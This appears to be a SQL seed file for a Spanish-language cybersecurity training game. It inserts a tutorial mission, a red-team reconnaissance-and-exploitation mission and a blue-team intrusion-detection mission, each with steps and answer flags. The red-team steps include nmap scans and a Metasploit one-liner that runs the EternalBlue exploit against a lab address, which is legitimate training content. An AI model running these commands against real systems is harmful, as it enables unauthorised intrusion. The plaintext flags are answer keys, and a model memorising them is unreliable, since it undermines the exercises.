-- HMAC key for seed signing (in production: use secret, here: fixed for dev)
-- seed_hmac = HMAC_SHA256(seed, 'dev-secret-key')

-- Tutorial mission (both roles)
insert into public.missions (role, map_type, difficulty, title, description, steps, flags, xp_reward, seed, seed_hmac)
values (
  'tutorial', 'corporate', 1,
  'Primeros Pasos',
  'Aprende a moverte, interactuar con dispositivos y usar la terminal.',
  '[{"id": "move", "type": "move", "target": "workstation-1", "description": "Muévete hacia la workstation marcada"}, {"id": "interact", "type": "interact", "target": "workstation-1", "description": "Haz clic en la workstation para abrir la terminal"}, {"id": "command", "type": "command", "target": "workstation-1", "command": "ls", "description": "Ejecuta ls para ver archivos"}, {"id": "flag", "type": "submit_flag", "target": "workstation-1", "flag": "flag{tutorial_complete}", "description": "Envía la bandera encontrada"}]',
  '[{"id": "tutorial_flag", "flag_hash": "$argon2id$v=19$m=65536,t=3,p=4$...", "xp": 50}]',
  100,
  'tutorial-seed-001',
  'hmac-tutorial-seed-001-dev'
);

-- Red Team mission
insert into public.missions (role, map_type, difficulty, title, description, steps, flags, xp_reward, seed, seed_hmac)
values (
  'red_team', 'corporate', 2,
  'Reconocimiento Inicial',
  'Realiza reconocimiento de la red corporativa y encuentra la workstation vulnerable.',
  '[{"id": "recon", "type": "command", "target": "router-1", "command": "nmap -sS 192.168.1.0/24", "description": "Escanea la red para descubrir hosts"}, {"id": "enum", "type": "command", "target": "workstation-1", "command": "nmap -sV -p 445 192.168.1.50", "description": "Enumera servicios en la workstation objetivo"}, {"id": "exploit", "type": "command", "target": "workstation-1", "command": "msfconsole -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 192.168.1.50; run'", "description": "Explotación EternalBlue"}, {"id": "flag", "type": "submit_flag", "target": "workstation-1", "flag": "flag{eternalblue_pwned}", "description": "Envía la bandera del sistema comprometido"}]',
  '[{"id": "red_flag_1", "flag_hash": "$argon2id$v=19$m=65536,t=3,p=4$...", "xp": 150}]',
  250,
  'red-seed-001',
  'hmac-red-seed-001-dev'
);

-- Blue Team mission
insert into public.missions (role, map_type, difficulty, title, description, steps, flags, xp_reward, seed, seed_hmac)
values (
  'blue_team', 'corporate', 2,
  'Detección de Intrusión',
  'Analiza logs y detecta el escaneo de puertos en la red.',
  '[{"id": "monitor", "type": "command", "target": "siem-1", "command": "tail -f /var/log/suricata/eve.json | jq \"select(.alert)\"", "description": "Monitoriza alertas de Suricata en tiempo real"}, {"id": "analyze", "type": "command", "target": "siem-1", "command": "grep \"ET SCAN\" /var/log/suricata/eve.json | head -20", "description": "Busca firmas de escaneo de puertos"}, {"id": "investigate", "type": "command", "target": "workstation-1", "command": "lastb | head -20", "description": "Revisa intentos de login fallidos"}, {"id": "flag", "type": "submit_flag", "target": "siem-1", "flag": "flag{scan_detected_192_168_1_100}", "description": "Envía la IP del atacante detectado"}]',
  '[{"id": "blue_flag_1", "flag_hash": "$argon2id$v=19$m=65536,t=3,p=4$...", "xp": 150}]',
  250,
  'blue-seed-001',
  'hmac-blue-seed-001-dev'
);